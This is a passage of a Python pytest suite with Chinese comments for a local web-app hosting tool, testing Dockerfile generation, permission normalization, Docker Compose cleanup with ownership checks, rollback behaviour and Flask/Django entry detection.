        install="pip install -r requirements.txt",
        start='sh -c "alembic upgrade head && exec uvicorn main:app --host 0.0.0.0 --port 8000"',
    )
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert 'pip install "gunicorn' not in text


# ---- BUG-910：stop 不得清除 pending ------------------------------------------


def test_pending_static_stop_preserves_pending_gate(
    workspace: Workspace, registry: Registry, config
) -> None:
    """BUG-910：pending→stop→start 不得进入静态托管路径（BUG-908 绕过）。"""
    manifest = make_static_manifest("demo")
    manifest.save(workspace.app_manifest_path("demo"))
    registry.upsert_from_manifest(manifest)
    workspace.ensure_app_dirs("demo")
    (workspace.app_current("demo") / "index.html").write_text("<html>hi</html>")

    with pytest.raises(LifecycleError, match="pending"):
        start_instance(workspace, config, registry, "demo")

    stopped = stop_instance_op(workspace, config, registry, "demo")
    assert stopped.status == Status.PENDING
    reloaded = InstanceManifest.load(workspace.app_manifest_path("demo"))
    assert reloaded.status == Status.PENDING

    with pytest.raises(LifecycleError, match="pending"):
        start_instance(workspace, config, registry, "demo")
    assert registry.get_instance("demo")["status"] == Status.PENDING.value


def test_pending_container_stop_preserves_pending(
    workspace: Workspace, registry: Registry, config, monkeypatch
) -> None:
    """BUG-910：pending 容器实例 stop 保留 pending，且不调用 docker。"""

    class _NoDocker:
        calls: list[str] = []

        def __init__(self, *args, **kwargs) -> None:
            _NoDocker.calls.append("init")

        def stop(self, *args, **kwargs) -> None:
            _NoDocker.calls.append("stop")

    monkeypatch.setattr("local_webpage_access.hosting.DockerRuntime", _NoDocker)
    manifest = make_container_manifest("api")
    manifest.status = Status.PENDING
    manifest.save(workspace.app_manifest_path("api"))
    registry.upsert_from_manifest(manifest)
    workspace.ensure_app_dirs("api")

    stopped = stop_instance_op(workspace, config, registry, "api")
    assert stopped.status == Status.PENDING
    assert _NoDocker.calls == []
    reloaded = InstanceManifest.load(workspace.app_manifest_path("api"))
    assert reloaded.status == Status.PENDING


def test_confirmed_static_stop_still_marks_stopped(
    workspace: Workspace, registry: Registry, config
) -> None:
    """反向验证：已确认（stopped）实例的 stop 语义不变。"""
    manifest = make_static_manifest("demo", status=Status.STOPPED)
    manifest.save(workspace.app_manifest_path("demo"))
    registry.upsert_from_manifest(manifest)
    workspace.ensure_app_dirs("demo")
    (workspace.app_current("demo") / "index.html").write_text("<html>hi</html>")

    stopped = stop_instance_op(workspace, config, registry, "demo")
    assert stopped.status == Status.STOPPED


# ---- BUG-911：工厂引号不得破坏 shell 函数 ------------------------------------


def test_shell_function_start_script_survives_factory_quoting(
    workspace: Workspace,
) -> None:
    """BUG-911：合法 shell 函数定义 ``start() { ... }`` 不得被当成
    工厂目标加引号——渲染后脚本必须仍通过 sh -n。"""
    script = "start() { exec node server.js; }; start"
    manifest = _mk_manifest(kind=Kind.NODE, install="npm ci", start=script)
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    inner = _cmd_script(text)
    assert inner == script  # 逐字保留（无 "start()" 引号化）
    proc = _sh_n__bug909_911(inner)
    assert proc.returncode == 0, proc.stderr


def test_gunicorn_factory_target_still_quoted(workspace: Workspace) -> None:
    """反向验证：带冒号的 Gunicorn 工厂目标 module:factory() 仍补引号。"""
    manifest = _mk_manifest(
        install="pip install -r requirements.txt",
        start="sh -c 'gunicorn -b 0.0.0.0:8000 flaskr:create_app()'",
    )
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    inner = _cmd_script(text)
    assert '"flaskr:create_app()"' in inner
    proc = _sh_n__bug909_911(inner)
    assert proc.returncode == 0, proc.stderr


# ---- merged from test_bug1052_1053_container_source_and_cleanup.py ----

_WORKING_DIR_FORMAT = (
    '{{index .Config.Labels "com.docker.compose.project.working_dir"}}'
)

#: 本机 Compose 5.8.1 对重启循环容器的真实 ``ps --format json`` 输出（截取关键字段）。
_RESTARTING_PS_JSON = (
    '{"ID":"8076e6a5d8e0","Image":"python:3.13-slim","Name":"lwa-api",'
    '"Project":"lwa-api","Service":"app","State":"restarting",'
    '"Status":"Restarting (1) 12 seconds ago","ExitCode":0,"Health":""}\n'
)


# ---- 公共辅助 ----------------------------------------------------------------


def _manifest__bug1052_1053_container_source_and_cleanup(
    mid: str = "api",
    *,
    kind: Kind = Kind.PYTHON,
    run_as_non_root: bool | None = True,
    install: str | None = "pip install -r requirements.txt",
    start: str | None = "uvicorn main:app",
) -> InstanceManifest:
    return make_container_manifest(
        mid,
        kind=kind,
        container=ContainerConfig(
            projectName=f"lwa-{mid}",
            internalPort=8000,
            composePath="docker/compose.yaml",
            dockerfilePath="docker/Dockerfile",
            runAsNonRoot=run_as_non_root,
        ),
        entry=EntryConfig(install=install, start=start),
    )


def _seed_app(workspace: Workspace, mid: str = "api") -> None:
    workspace.ensure_app_dirs(mid)
    workspace.app_data(mid).mkdir(parents=True, exist_ok=True)


def _seed_source(
    workspace: Workspace,
    mid: str = "api",
    *,
    file_mode: int = 0o644,
    dir_mode: int = 0o755,
) -> Path:
    """在 ``current/`` 下放一个最小源码树，并显式设置权限位（不依赖测试进程 umask）。"""
    _seed_app(workspace, mid)
    current = workspace.app_current(mid)
    pkg = current / "app_pkg"
    pkg.mkdir(parents=True)
    (pkg / "__init__.py").write_text("x = 1\n", encoding="utf-8")
    (current / "requirements.txt").write_text("flask\n", encoding="utf-8")
    for directory in (current, pkg):
        directory.chmod(dir_mode)
    for path in (pkg / "__init__.py", current / "requirements.txt"):
        path.chmod(file_mode)
    return current


class _FakeDocker:
    """记录 docker 子进程命令；命令行里出现关键字时返回预设结果，否则成功。"""

    def __init__(self) -> None:
        self.calls: list[list[str]] = []
        self.rules: list[tuple[str, ComposeResult]] = []

    def __call__(self, args, *, cwd, log_path=None, timeout=60, **kw) -> ComposeResult:
        args = list(args)
        self.calls.append(args)
        for key, result in self.rules:
            if key in args:
                return ComposeResult(
                    args=args,
                    returncode=result.returncode,
                    stdout=result.stdout,
                    stderr=result.stderr,
                )
        return ComposeResult(args=args, returncode=0)

    def matching(self, *keywords: str) -> list[list[str]]:
        return [c for c in self.calls if all(k in c for k in keywords)]


def _seed_manifest_only(workspace: Workspace, mid: str = "api") -> InstanceManifest:
    """有 manifest（容器身份完整）但没有 compose.yaml：首次失败回滚之后的现场。"""
    _seed_app(workspace, mid)
    manifest = _manifest__bug1052_1053_container_source_and_cleanup(mid)
    manifest.status = Status.FAILED  # 首次启动失败后的现场状态
    manifest.save(workspace.app_manifest_path(mid))
    return manifest


@pytest.fixture()
def lwa_log(monkeypatch: pytest.MonkeyPatch, caplog: pytest.LogCaptureFixture):
    """捕获产品日志；setup_logging 会关掉 propagate，须先打开才收得到。"""
    logger = logging.getLogger("local_webpage_access")
    monkeypatch.setattr(logger, "propagate", True, raising=False)
    caplog.set_level(logging.DEBUG, logger="local_webpage_access")
    return lambda: [
        r.getMessage() for r in caplog.records if r.name.startswith("local_webpage_access")
    ]


# ---- BUG-1052：受限 umask 下容器源码对运行用户不可读 ----------------------------


@pytest.mark.parametrize(
    ("file_mode", "dir_mode", "unreadable"),
    [
        (0o600, 0o700, True),  # umask 077：现场形态
        (0o640, 0o750, True),  # umask 007：属组是宿主的组，镜像内对运行用户无效
        (0o664, 0o775, False),  # umask 002
        (0o644, 0o755, False),  # umask 022
    ],
)
def test_unreadable_by_others_judges_from_other_bits(
    tmp_path: Path, file_mode: int, dir_mode: int, unreadable: bool
) -> None:
    from local_webpage_access.dockerfile_templates import _unreadable_by_others

    root = tmp_path / "tree"
    (root / "pkg").mkdir(parents=True)
    (root / "pkg" / "__init__.py").write_text("x = 1\n", encoding="utf-8")
    (root / "pkg" / "__init__.py").chmod(file_mode)
    (root / "pkg").chmod(dir_mode)
    root.chmod(0o755)

    assert _unreadable_by_others(root) is unreadable


def test_unreadable_by_others_flags_unreadable_directory(tmp_path: Path) -> None:
    """目录本身 0700 时，里面文件再可读运行用户也进不去。"""
    from local_webpage_access.dockerfile_templates import _unreadable_by_others

    root = tmp_path / "tree"
    root.mkdir()
    (root / "secret_dir").mkdir()
    (root / "secret_dir" / "a.py").write_text("a\n", encoding="utf-8")
    (root / "secret_dir" / "a.py").chmod(0o644)
    (root / "secret_dir").chmod(0o700)
    root.chmod(0o755)

    assert _unreadable_by_others(root) is True


def test_unreadable_by_others_skips_ignored_dirs_and_symlinks(tmp_path: Path) -> None:
    """不进镜像的 node_modules 与符号链接本身不算；读不到的条目不臆断。"""
    from local_webpage_access.dockerfile_templates import _unreadable_by_others

    root = tmp_path / "tree"
    (root / "node_modules" / "dep").mkdir(parents=True)
    (root / "node_modules" / "dep" / "index.js").write_text("0\n", encoding="utf-8")
    (root / "node_modules" / "dep" / "index.js").chmod(0o600)
    target = tmp_path / "elsewhere" / "private.key"
    target.parent.mkdir()
    target.write_text("k\n", encoding="utf-8")
    target.chmod(0o600)
    os.symlink(target, root / "private.key")
    (root / "app.py").write_text("print(1)\n", encoding="utf-8")
    for directory in (root, root / "node_modules", root / "node_modules" / "dep"):
        directory.chmod(0o755)
    (root / "app.py").chmod(0o644)

    assert _unreadable_by_others(root) is False
    assert _unreadable_by_others(tmp_path / "missing") is False


def test_unreadable_by_others_keeps_executable_bit_semantics(tmp_path: Path) -> None:
    """umask 077 下脚本 0700、目录 0700、文件 0600：都要归一化。"""
    from local_webpage_access.dockerfile_templates import _unreadable_by_others

    root = tmp_path / "tree"
    (root / "bin").mkdir(parents=True)
    (root / "bin" / "entry.sh").write_text("#!/bin/sh\n", encoding="utf-8")
    (root / "bin" / "entry.sh").chmod(0o700)
    (root / "bin").chmod(0o700)
    (root / "main.py").write_text("print(1)\n", encoding="utf-8")
    (root / "main.py").chmod(0o600)

    assert _unreadable_by_others(root) is True


@pytest.mark.parametrize(
    ("kind", "install", "start"),
    [
        (Kind.PYTHON, "pip install -r requirements.txt", "uvicorn main:app"),
        (Kind.NODE, "npm ci", "node server.js"),
        # generic 兜底（kind 既非 python 也 node 的异常形态）
        (Kind.STATIC, None, "python -m http.server 8000"),
    ],
)
def test_dockerfile_normalizes_modes_for_restricted_source(
    workspace: Workspace, kind: Kind, install: str | None, start: str | None
) -> None:
    """源码对运行用户不可读：USER 之前补一条 chmod，与 chown 同在一条 RUN 里。"""
    _seed_source(workspace, file_mode=0o600, dir_mode=0o700)
    m = _manifest__bug1052_1053_container_source_and_cleanup(kind=kind, install=install, start=start)
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    lines = content.splitlines()

    user_idx = next(i for i, ln in enumerate(lines) if ln.startswith("USER "))
    user = lines[user_idx].split(" ", 1)[1]
    fix_idx = next(i for i, ln in enumerate(lines) if "chmod -R a+rX /app" in ln)
    assert fix_idx == user_idx - 2
    assert lines[fix_idx] == f"RUN chown -R {user} /app && chmod -R a+rX /app"
    assert lines[user_idx - 1] == "ENV HOME=/tmp"
    assert content.count("chmod") == 1  # 不多占一层

    from local_webpage_access.security import audit_dockerfile

    codes = [f.code for f in audit_dockerfile(content)]
    assert "no_user" not in codes and "root_user" not in codes


@pytest.mark.parametrize(
    ("kind", "install", "start"),
    [
        (Kind.PYTHON, "pip install -r requirements.txt", "uvicorn main:app"),
        (Kind.NODE, "npm ci", "node server.js"),
        (Kind.STATIC, None, "python -m http.server 8000"),
    ],
)
def test_dockerfile_unchanged_for_world_readable_source(
    workspace: Workspace, kind: Kind, install: str | None, start: str | None
) -> None:
    """常规权限：输出与修复前逐字相同，不多出 chmod。"""
    _seed_source(workspace, file_mode=0o644, dir_mode=0o755)
    m = _manifest__bug1052_1053_container_source_and_cleanup(kind=kind, install=install, start=start)
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    lines = content.splitlines()

    assert "chmod" not in content
    user_idx = next(i for i, ln in enumerate(lines) if ln.startswith("USER "))
    user = lines[user_idx].split(" ", 1)[1]
    assert lines[user_idx - 2] == f"RUN chown -R {user} /app"
    assert lines[user_idx - 1] == "ENV HOME=/tmp"


def test_dockerfile_normalizes_when_only_generated_helper_is_restricted(workspace: Workspace) -> None:
    """lwa 自己写出的 helper 随进程 umask 落盘：源码可读也要归一化。"""
    _seed_source(workspace)
    helper = workspace.app_docker("api") / "lwa_static_wsgi.py"
    helper.write_text("# helper\n", encoding="utf-8")
    helper.chmod(0o600)

    content = generate_dockerfile(_manifest__bug1052_1053_container_source_and_cleanup(), workspace).read_text(encoding="utf-8")

    assert "chmod -R a+rX /app" in content


def test_dockerfile_root_instance_needs_no_normalization(workspace: Workspace) -> None:
    """root 运行（legacy / 显式 root）读得到任何文件：不加 chmod，也不加 USER。"""
    _seed_source(workspace, file_mode=0o600, dir_mode=0o700)

    content = generate_dockerfile(_manifest__bug1052_1053_container_source_and_cleanup(run_as_non_root=None), workspace).read_text(
        encoding="utf-8"
    )

    assert "chmod" not in content and "\nUSER " not in content


def test_needs_mode_normalization_follows_copy_prefix(workspace: Workspace) -> None:
    """只看会被 COPY 的子树：sourceSubdir 之外的受限文件不触发。"""
    from local_webpage_access.dockerfile_templates import _needs_mode_normalization

    current = _seed_source(workspace)
    outside = current / "README.md"
    outside.write_text("doc\n", encoding="utf-8")
    outside.chmod(0o600)
    m = _manifest__bug1052_1053_container_source_and_cleanup()
    m.sourceSubdir = "server"
    assert _needs_mode_normalization(m, workspace, current) is False

    (current / "server").mkdir()
    (current / "server" / "main.py").write_text("print(1)\n", encoding="utf-8")
    (current / "server" / "main.py").chmod(0o600)
    assert _needs_mode_normalization(m, workspace, current) is True
    assert _needs_mode_normalization(m, workspace, None) is False


def test_needs_mode_normalization_never_breaks_on_unreadable_tree(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    """只是附加保护：扫描自身出错时按「不需要」处理，不能让 Dockerfile 生成失败。"""
    current = _seed_source(workspace, file_mode=0o600)

    def _boom(_path: Path) -> bool:
        raise OSError("scan failed")

    monkeypatch.setattr(
        "local_webpage_access.dockerfile_templates._unreadable_by_others", _boom
    )
    content = generate_dockerfile(_manifest__bug1052_1053_container_source_and_cleanup(), workspace).read_text(encoding="utf-8")
    assert "chmod" not in content
    assert "USER " in content
    assert current.is_dir()


# ---- BUG-1053：compose.yaml 缺失时仍能定位并收回实例资源 ------------------------


def test_status_observes_restarting_container_without_compose_file(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    """回滚 / remove 之前的观测：文件没了也要看得到重启循环的容器。"""
    _seed_manifest_only(workspace)
    fake = _FakeDocker()
    fake.rules.append(("ps", ComposeResult(args=[], returncode=0, stdout=_RESTARTING_PS_JSON)))
    monkeypatch.setattr(dr, "_execute", fake)

    status = DockerRuntime(workspace).status("api")

    assert status is not None and status.state == "restarting"
    assert status.is_running is False  # 正因如此回滚原先把它当成「没有容器」
    assert fake.calls == [["docker", "compose", "-p", "lwa-api", "ps", "--format", "json", "--all", "app"]]


def test_down_without_compose_file_reclaims_by_project_after_ownership_check(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    _seed_manifest_only(workspace)
    fake = _FakeDocker()
    fake.rules.append(("ps", ComposeResult(args=[], returncode=0, stdout="be49c713f288\n")))
    fake.rules.append(
        ("inspect", ComposeResult(args=[], returncode=0, stdout=f"{workspace.app_docker('api')}\n"))
    )
    monkeypatch.setattr(dr, "_execute", fake)

    DockerRuntime(workspace).down("api")

    assert fake.calls[0] == [
        "docker", "ps", "-aq", "--filter", "label=com.docker.compose.project=lwa-api",
    ]
    assert fake.calls[1] == ["docker", "inspect", "--format", _WORKING_DIR_FORMAT, "be49c713f288"]
    assert fake.calls[2] == ["docker", "compose", "-p", "lwa-api", "down"]
    assert len(fake.calls) == 3  # 不再走带 -f 的原命令


def test_down_without_compose_file_resolves_real_paths_for_ownership(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    """compose 记录的目录可能是未解析的路径（/tmp → /private/tmp）：按真实路径比较。"""
    _seed_manifest_only(workspace)
    recorded = os.path.realpath(workspace.app_docker("api"))
    fake = _FakeDocker()
    fake.rules.append(("ps", ComposeResult(args=[], returncode=0, stdout="cid1\n")))
    fake.rules.append(("inspect", ComposeResult(args=[], returncode=0, stdout=f"{recorded}\n")))
    monkeypatch.setattr(dr, "_execute", fake)

    DockerRuntime(workspace).down("api")

    assert fake.matching("down") == [["docker", "compose", "-p", "lwa-api", "down"]]


def test_stop_without_compose_file_uses_project_name(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    _seed_manifest_only(workspace)
    fake = _FakeDocker()
    monkeypatch.setattr(dr, "_execute", fake)

    DockerRuntime(workspace).stop("api")

    assert fake.matching("stop") == [["docker", "compose", "-p", "lwa-api", "stop"]]
    assert fake.matching("inspect") == []  # 没有容器：无需核对，直接按项目收网络


@pytest.mark.parametrize(
    ("label_output", "reason"),
    [
        ("/other-workspace/apps/api/docker\n", "不属于本工作区"),
        ("\n", "不属于本工作区"),  # 标签为空：无法证明归属
        ("<no value>\n", "不属于本工作区"),
    ],
)
def test_down_without_compose_file_refuses_foreign_containers(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch, label_output: str, reason: str
) -> None:
    """同名实例可能在别的工作区：归属对不上就中止，绝不删除。"""
    _seed_manifest_only(workspace)
    fake = _FakeDocker()
    fake.rules.append(("ps", ComposeResult(args=[], returncode=0, stdout="cid1\n")))
    fake.rules.append(("inspect", ComposeResult(args=[], returncode=0, stdout=label_output)))
    monkeypatch.setattr(dr, "_execute", fake)

    with pytest.raises(DockerError, match=reason):
        DockerRuntime(workspace).down("api")

    assert fake.matching("down") == []


@pytest.mark.parametrize(
    "failing_step",
    ["ps", "inspect"],
)
def test_down_without_compose_file_fails_closed_when_ownership_unknown(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch, failing_step: str
) -> None:
    """核对命令本身失败：同样中止，不带着未知归属去 down。"""
    _seed_manifest_only(workspace)
    fake = _FakeDocker()
    fake.rules.append(
        (failing_step, ComposeResult(args=[], returncode=1, stderr="daemon unreachable"))
    )
    fake.rules.append(("ps", ComposeResult(args=[], returncode=0, stdout="cid1\n")))
    monkeypatch.setattr(dr, "_execute", fake)

    with pytest.raises(DockerError, match="无法核对容器归属"):
        DockerRuntime(workspace).down("api")

    assert fake.matching("down") == []


def test_down_without_compose_file_requires_manifest_identity(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    """连 manifest 都没有：无从得知项目身份，明确报错而不是猜。"""
    workspace.ensure_app_dirs("api")
    fake = _FakeDocker()
    monkeypatch.setattr(dr, "_execute", fake)

    with pytest.raises(DockerError, match="无法读取 manifest 容器身份"):
        DockerRuntime(workspace).down("api")

    assert fake.matching("down") == []


def test_status_without_compose_file_or_manifest_falls_back_to_original_command(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    """从未部署过的实例（无 compose.yaml 也无 manifest）：观测行为与修复前一致。"""
    workspace.ensure_app_dirs("api")
    fake = _FakeDocker()
    fake.rules.append(
        ("ps", ComposeResult(args=[], returncode=1, stderr="compose file … is invalid"))
    )
    monkeypatch.setattr(dr, "_execute", fake)

    assert DockerRuntime(workspace).status("api") is None
    assert fake.calls[0][1] == "compose" and "-f" in fake.calls[0]


def test_compose_file_present_keeps_file_based_commands(
    workspace: Workspace, monkeypatch: pytest.MonkeyPatch
) -> None:
    """文件在：命令与修复前完全相同，也不多做归属核对。"""
    _seed_app(workspace)
    workspace.app_compose_path("api").write_text("name: lwa-api\nservices: {}\n", encoding="utf-8")
    fake = _FakeDocker()
    monkeypatch.setattr(dr, "_execute", fake)

    DockerRuntime(workspace).down("api")
    DockerRuntime(workspace).stop("api")
    DockerRuntime(workspace).status("api")

    assert len(fake.calls) == 3
    for call in fake.calls:
        assert call[:2] == ["docker", "compose"] and "-f" in call
        assert "-p" not in call
    assert not any("label=" in " ".join(c) for c in fake.calls)


# ---- BUG-1053：首次失败回滚必须 down 掉重启循环的容器 ----------------------------


def _patch_runtime(monkeypatch: pytest.MonkeyPatch, *, state: str | None, down_calls: list):
    def _status(self, instance_id: str):
        if state is None:
            return None
        return dr.ContainerStatus(service="app", name="lwa-api", state=state)

    monkeypatch.setattr(dr.DockerRuntime, "is_running", lambda self, instance_id: False)
    monkeypatch.setattr(dr.DockerRuntime, "status", _status)
    monkeypatch.setattr(
        dr.DockerRuntime, "down", lambda self, instance_id, **kw: down_calls.append(instance_id)
    )


@pytest.mark.parametrize(
    ("state", "expect_down", "expect_started"),
    [
        ("restarting", True, True),  # 现场：启动即崩、重启循环
        ("exited", True, True),
        ("paused", True, True),
        ("created", True, False),  # 容器已建但进程没跑过
        (None, False, False),  # 确实没有容器（构建期失败）
    ],
)
def test_rollback_downs_existing_container_whatever_its_state(
    workspace: Workspace,
    registry,
    config,
    monkeypatch: pytest.MonkeyPatch,
    state: str | None,
    expect_down: bool,
    expect_started: bool,
) -> None:
    """回滚不能把「不在 running」当成「没有容器」；启动过的容器按有副作用保守处理。"""
    _seed_app(workspace)
    m = _manifest__bug1052_1053_container_source_and_cleanup()
    m.capabilityContract = {"requiresMigrations": True}
    m.save(workspace.app_manifest_path("api"))
    down_calls: list[str] = []
    _patch_runtime(monkeypatch, state=state, down_calls=down_calls)

    result = _rollback_attempt(
        workspace,
        config,
        registry,
        "api",
        m,
        attempt_id="attempt-api-0",
        snapshot=_snapshot_attempt(workspace, registry, "api", m),
    )

    assert down_calls == (["api"] if expect_down else [])
    assert ("container" in result.rolledBackItems) is expect_down
    assert result.rollbackSucceeded is True
    # 跑过进程的容器可能执行过迁移：不允许自动降级；created / 无容器才安全。
    assert result.automaticFallbackSafe is (not expect_started)


def test_rollback_down_failure_on_restarting_container_is_a_residual(
    workspace: Workspace, registry, config, monkeypatch: pytest.MonkeyPatch
) -> None:
    """down 失败时必须记残留，回滚不得报成功。"""
    _seed_app(workspace)
    m = _manifest__bug1052_1053_container_source_and_cleanup()
    m.save(workspace.app_manifest_path("api"))

    def _down(self, instance_id: str, **kw):
        raise DockerError("daemon 不可达", instance_id=instance_id, action="down")

    _patch_runtime(monkeypatch, state="restarting", down_calls=[])
    monkeypatch.setattr(dr.DockerRuntime, "down", _down)

    result = _rollback_attempt(
        workspace,
        config,
        registry,
        "api",
        m,
        attempt_id="attempt-api-0",
        snapshot=_snapshot_attempt(workspace, registry, "api", m),
    )

    assert result.rollbackSucceeded is False
    assert result.automaticFallbackSafe is False
    assert any(item.startswith("container") for item in result.residualItems)


def test_rollback_ignores_non_status_test_double(workspace, registry, config, monkeypatch):
    """测试替身返回的不是真实观测快照：按无容器处理，不臆断。"""
    from unittest.mock import MagicMock

    _seed_app(workspace)
    m = _manifest__bug1052_1053_container_source_and_cleanup()
    m.save(workspace.app_manifest_path("api"))
    runtime = MagicMock()
    runtime.is_running.return_value = False
    monkeypatch.setattr(
        dr, "DockerRuntime", lambda workspace, registry=None: runtime
    )

    result = _rollback_attempt(
        workspace,
        config,
        registry,
        "api",
        m,
        attempt_id="attempt-api-0",
        snapshot=_snapshot_attempt(workspace, registry, "api", m),
    )

    runtime.down.assert_not_called()
    assert "container" not in result.rolledBackItems


def test_remove_reclaims_leftover_container_without_compose_file(
    workspace: Workspace,
    registry,
    config,
    monkeypatch: pytest.MonkeyPatch,
    lwa_log,
) -> None:
    """现场复现路径：首次失败回滚后 compose.yaml 已被删，remove 仍须收回容器与网络。"""
    _seed_manifest_only(workspace)
    fake = _FakeDocker()
    fake.rules.append(("ps", ComposeResult(args=[], returncode=0, stdout="be49c713f288\n")))
    fake.rules.append(
        ("inspect", ComposeResult(args=[], returncode=0, stdout=f"{workspace.app_docker('api')}\n"))
    )
    monkeypatch.setattr(dr, "_execute", fake)

    remove_instance(workspace, config, registry, "api")

    assert fake.matching("stop") == [["docker", "compose", "-p", "lwa-api", "stop"]]
    assert fake.matching("down") == [["docker", "compose", "-p", "lwa-api", "down"]]
    stages = [msg for msg in lwa_log() if msg.startswith("remove stage=")]
    assert any(
        s.startswith("remove stage=stop instance=api ") and s.endswith("result=ok") for s in stages
    ), stages
    assert any(
        s.startswith("remove stage=compose_down instance=api ") and s.endswith("result=ok")
        for s in stages
    ), stages
    assert not any("result=warn" in s for s in stages), stages


def test_remove_reports_when_leftover_container_cannot_be_reclaimed(
    workspace: Workspace,
    registry,
    config,
    monkeypatch: pytest.MonkeyPatch,
    lwa_log,
) -> None:
    """归属对不上（别的工作区的同名实例）：不删除，并如实记 warn 而不是报 ok。"""
    _seed_manifest_only(workspace)
    fake = _FakeDocker()
    fake.rules.append(("ps", ComposeResult(args=[], returncode=0, stdout="cid1\n")))
    fake.rules.append(
        ("inspect", ComposeResult(args=[], returncode=0, stdout="/elsewhere/apps/api/docker\n"))
    )
    monkeypatch.setattr(dr, "_execute", fake)

    remove_instance(workspace, config, registry, "api")

    assert fake.matching("down") == []
    stages = [msg for msg in lwa_log() if msg.startswith("remove stage=compose_down instance=api ")]
    assert stages and "result=warn" in stages[0] and "不属于本工作区" in stages[0], stages


# ---- merged from test_imp066_gunicorn_wsgi.py ----

def _flask_project(root: Path, *, files: dict[str, str] | None = None) -> None:
    (root / "requirements.txt").write_text("flask==3.0.0\n", encoding="utf-8")
    for name, body in (files or {"app.py": "from flask import Flask\napp = Flask(__name__)\n"}).items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body, encoding="utf-8")


def test_flask_unique_app_entry_gets_gunicorn(tmp_path: Path) -> None:
    _flask_project(tmp_path)
    result = Scanner().detect(tmp_path)
    assert result.entry.start == "gunicorn --workers 1 --threads 4 -b 0.0.0.0:5000 app:app"
    assert any("IMP-066" in n for n in result.notes)


def test_flask_factory_entry(tmp_path: Path) -> None:
    _flask_project(tmp_path, files={"app/__init__.py": "from flask import Flask\ndef create_app():\n    return Flask(__name__)\n"})
    result = Scanner().detect(tmp_path)
    # 工厂形态含 ()，preflight 会自动 sh -c 包裹（预期行为）
    assert result.entry.start.startswith("sh -c 'gunicorn")
    assert "app:create_app()" in result.entry.start


def test_flask_multiple_candidates_falls_back_with_warning(tmp_path: Path) -> None:
    _flask_project(
        tmp_path,
        files={
            "app.py": "from flask import Flask\napp = Flask(__name__)\n",
            "wsgi.py": "from flask import Flask\napp = Flask(__name__)\n",
        },
    )
    result = Scanner().detect(tmp_path)
    assert result.entry.start.startswith("flask --app")
    assert any(n.startswith("[预检警告]") and "IMP-066" in n for n in result.notes)
    assert dev_server_fallback_warning(result.entry.start)


def test_flask_declared_gunicorn_wins_without_inference(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text(
        "flask==3.0.0\ngunicorn==21.2.0\n", encoding="utf-8"
    )
    (tmp_path / "random.py").write_text("x = 1\n", encoding="utf-8")
    result = Scanner().detect(tmp_path)
    assert result.entry.start.startswith("gunicorn -b 0.0.0.0:5000")


def test_django_unique_wsgi_gets_gunicorn(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("django==5.0\n", encoding="utf-8")
    (tmp_path / "manage.py").write_text("# manage\n", encoding="utf-8")
    proj = tmp_path / "mysite"
    proj.mkdir()
    (proj / "wsgi.py").write_text(
        "import os\nfrom django.core.wsgi import get_wsgi_application\napplication = get_wsgi_application()\n",
        encoding="utf-8",
    )
    result = Scanner().detect(tmp_path)
    assert result.entry.start == (
        "gunicorn --workers 1 --threads 4 -b 0.0.0.0:8000 mysite.wsgi:application"
    )


def test_django_multiple_wsgi_falls_back(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("django==5.0\n", encoding="utf-8")
    (tmp_path / "manage.py").write_text("# manage\n", encoding="utf-8")
    for pkg in ("site_a", "site_b"):
        d = tmp_path / pkg
        d.mkdir()
        (d / "wsgi.py").write_text("application = object()\n", encoding="utf-8")
    result = Scanner().detect(tmp_path)
    assert result.entry.start.startswith("python manage.py runserver")
    assert any("多个候选" in n for n in result.notes)


def test_dockerfile_installs_platform_gunicorn_layer(workspace) -> None:
    """066.b/066.03：CMD 为 Gunicorn 且项目未声明时分层补装；已声明则不装。"""
    from local_webpage_access.models import EntryConfig

    manifest = make_container_manifest("demo")
    manifest.entry = EntryConfig(
        install="pip install -r requirements.txt",
        build=None,
        start="gunicorn --workers 1 --threads 4 -b 0.0.0.0:5000 app:app",
    )
    current = workspace.app_current("demo")
    current.mkdir(parents=True, exist_ok=True)
    (current / "requirements.txt").write_text("flask==3.0.0\n", encoding="utf-8")
    (current / "app.py").write_text("from flask import Flask\napp = Flask(__name__)\n", encoding="utf-8")

    out = generate_dockerfile(manifest, workspace)
    text = out.read_text(encoding="utf-8")
    assert 'pip install "gunicorn>=21,<23"' in text
    assert 'CMD ["gunicorn"' in text or "CMD gunicorn" in text
    # 用户依赖文件未被改写
    assert (current / "requirements.txt").read_text(encoding="utf-8") == "flask==3.0.0\n"

    # 项目已声明 gunicorn：尊重项目版本，不再补装
    (current / "requirements.txt").write_text("flask==3.0.0\ngunicorn==21.2.0\n", encoding="utf-8")
    out2 = generate_dockerfile(manifest, workspace)
    assert "gunicorn>=21" not in out2.read_text(encoding="utf-8")


def test_dockerfile_installs_gunicorn_for_factory_sh_c(workspace, tmp_path: Path) -> None:
    """工厂 ``create_app()`` 经预检包成 ``sh -c`` 后，仍要分层安装 Gunicorn。"""
    import shutil

    project = tmp_path / "project"
    project.mkdir()
    _flask_project(
        project,
        files={
            "app/__init__.py": (
                "from flask import Flask\n"
                "def create_app():\n"
                "    return Flask(__name__)\n"
            )
        },
    )
    result = Scanner().detect(project)
    assert result.entry.start is not None
    assert result.entry.start.startswith("sh -c '")
    assert "app:create_app()" in result.entry.start

    manifest = make_container_manifest("demo")
    manifest.entry = result.entry
    current = workspace.app_current("demo")
    shutil.copytree(project, current, dirs_exist_ok=True)

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert 'gunicorn>=21,<23' in text
